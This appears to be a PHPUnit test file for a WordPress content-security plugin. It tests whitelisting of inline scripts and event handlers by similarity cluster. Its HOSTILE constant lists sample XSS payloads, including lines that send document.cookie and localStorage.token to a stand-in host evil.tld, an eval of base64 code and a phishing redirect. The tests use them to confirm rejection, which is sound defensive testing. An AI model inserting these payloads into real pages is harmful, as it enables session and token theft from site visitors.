<?php declare(strict_types=1);
/**
 * Whitelisting by cluster (Nunil_Manipulate_DOM::check_cluster_whitelist).
 *
 * A content that is not in the database can be whitelisted because it belongs to a
 * whitelisted cluster. The classifier always returns the label of the nearest samples,
 * however far they are: a content is accepted only if it is within the DBSCAN radius
 * from a sample of the predicted cluster.
 */
final class Nunil_Cluster_WhitelistTest extends \WP_UnitTestCase {

	/**
	 * Contents unrelated to every cluster.
	 *
	 * @var array<int, string>
	 */
	const HOSTILE = array(
		'alert(1)',
		'fetch("https://evil.tld/?c="+document.cookie)',
		'document.write("<img src=x onerror=alert(1)>")',
		'new Image().src="//evil.tld/"+localStorage.token;',
		'eval(atob("YWxlcnQoMSk="))',
		'location="https://evil.tld/phish"',
	);

	public static function set_up_before_class(): void {
		parent::set_up_before_class();
		require_once __DIR__ . '/benchmark/class-nunil-bench-fixtures.php';
		require_once __DIR__ . '/benchmark/class-nunil-bench-runner.php';
	}

	public function set_up(): void {
		parent::set_up();
		\NUNIL\no_unsafe_inline_activate( false );
		Nunil_Bench_Fixtures::configure( 'protect-nonce' );
		Nunil_Bench_Fixtures::seed_db( 300 );
		Nunil_Bench_Runner::delete_models();
	}

	public function tear_down(): void {
		Nunil_Bench_Runner::delete_models();
		\NUNIL\no_unsafe_inline_deactivate( false );
		parent::tear_down();
	}

	/**
	 * Calls check_cluster_whitelist() on a content.
	 *
	 * @param \NUNIL\Nunil_Manipulate_DOM $dom     The object under test.
	 * @param string                      $content The content.
	 * @param string                      $tagname The tag name.
	 * @param string|null                 $event   The event attribute, for event handlers.
	 * @return string|false
	 */
	private function check( $dom, string $content, string $tagname, ?string $event = null ) {
		$method = new ReflectionMethod( $dom, 'check_cluster_whitelist' );
		nunil_test_accessible( $method );
		$digest = ( new \Beager\Nilsimsa( $content ) )->hexDigest();
		return $method->invoke( $dom, $digest, $tagname, $event );
	}

	public function test_new_variant_of_whitelisted_script_cluster_is_accepted(): void {
		$dom = new \NUNIL\Nunil_Manipulate_DOM();
		foreach ( array( 'a1b2c3d4e5', 'ffee001122', '0123456789' ) as $token ) {
			$script = sprintf( Nunil_Bench_Fixtures::SCRIPT_FAMILIES[0], $token );
			$this->assertNotFalse( $this->check( $dom, $script, 'script' ), "Variant with token $token must be whitelisted by cluster" );
		}
	}

	public function test_new_variant_of_not_whitelisted_script_cluster_is_rejected(): void {
		$dom    = new \NUNIL\Nunil_Manipulate_DOM();
		$script = sprintf( Nunil_Bench_Fixtures::SCRIPT_FAMILIES[4], 'a1b2c3d4e5' );
		$this->assertFalse( $this->check( $dom, $script, 'script' ) );
	}

	public function test_unrelated_scripts_are_rejected(): void {
		$dom = new \NUNIL\Nunil_Manipulate_DOM();
		foreach ( self::HOSTILE as $script ) {
			$this->assertFalse( $this->check( $dom, $script, 'script' ), "'$script' must not be whitelisted by cluster" );
		}
	}

	public function test_new_variant_of_whitelisted_event_cluster_is_accepted(): void {
		$dom    = new \NUNIL\Nunil_Manipulate_DOM();
		$script = sprintf( Nunil_Bench_Fixtures::EVENT_FAMILIES[0], 'a1b2c3d4e5' );
		$this->assertNotFalse( $this->check( $dom, $script, 'button', 'onclick' ) );
	}

	public function test_unrelated_event_handlers_are_rejected(): void {
		$dom = new \NUNIL\Nunil_Manipulate_DOM();
		foreach ( self::HOSTILE as $script ) {
			$this->assertFalse( $this->check( $dom, $script, 'button', 'onclick' ), "'$script' must not be whitelisted by cluster" );
		}
	}

	public function test_maximum_distance_follows_global_settings(): void {
		// Since 1.4.0 the option changes only the settings it contains.
		update_option( 'no-unsafe-inline-global-settings', array( 'dbscan_epsilon_inl' => 0 ) );

		$dom    = new \NUNIL\Nunil_Manipulate_DOM();
		$script = sprintf( Nunil_Bench_Fixtures::SCRIPT_FAMILIES[0], 'a1b2c3d4e5' );
		$this->assertFalse( $this->check( $dom, $script, 'script' ), 'With radius 0 only identical digests are accepted' );
	}

	/**
	 * The case of the block editor: wp-editor-js-before (_wpMetaBoxUrl, 169 characters, with
	 * the ID of the post and a nonce) captured 4 times, near a new variant (distance 20-35),
	 * and a large whitelisted cluster of other short scripts (userSettings, with the time)
	 * farther. Until 1.4.0 the far cluster won the vote of the k nearest neighbours and the
	 * radius check rejected the variant.
	 */
	public function test_a_small_near_cluster_is_not_outvoted_by_a_large_far_one(): void {
		global $wpdb;
		$meta_box = function ( int $post, string $nonce ): string {
			return "\nvar _wpMetaBoxUrl = \"http://localhost:8080/wp-admin/post.php?post=$post&action=edit&meta-box-loader=1&meta-box-loader-nonce=$nonce\";\n//# sourceURL=wp-editor-js-before\n";
		};
		$row  = new ReflectionMethod( 'Nunil_Bench_Fixtures', 'inline_row' );
		$bulk = new ReflectionMethod( 'Nunil_Bench_Fixtures', 'bulk_insert' );
		nunil_test_accessible( $row );
		nunil_test_accessible( $bulk );
		$rows = array();
		foreach ( array( array( 14, 'a3f09c1d2e' ), array( 18, '5b7e0d9c41' ), array( 21, 'c08e6f2a97' ), array( 23, '1d4b8e73f0' ) ) as $variant ) {
			$rows[] = $row->invoke( null, 'script-src', 'script', $meta_box( $variant[0], $variant[1] ), 'Cl_meta_box', 1 );
		}
		for ( $i = 0; $i < 95; $i++ ) {
			$user_settings = "\nvar userSettings = {\"url\":\"/\",\"uid\":\"1\",\"time\":\"" . ( 1798796311 + 37 * $i ) . "\",\"secure\":\"\"};\n//# sourceURL=utils-js-extra\n";
			$rows[]        = $row->invoke( null, 'script-src', 'script', $user_settings, 'Cl_user_settings', 1 );
		}
		// Only these rows, as the inline scripts of a site where those two families are the nearest.
		$wpdb->query( 'DELETE FROM `' . esc_sql( $wpdb->prefix . 'nunil_inline_scripts' ) . '`' ); // phpcs:ignore WordPress.DB
		$bulk->invoke( null, $wpdb->prefix . 'nunil_inline_scripts', $rows );
		wp_cache_flush();
		\NUNIL\Nunil_Lib_Utils::set_last_modified( 'inline_scripts' );
		Nunil_Bench_Runner::delete_models();

		$dom = new \NUNIL\Nunil_Manipulate_DOM();
		$this->assertSame( 'Cl_meta_box', $this->check( $dom, $meta_box( 1, '9e2c47b0d1' ), 'script' ) );
	}
}
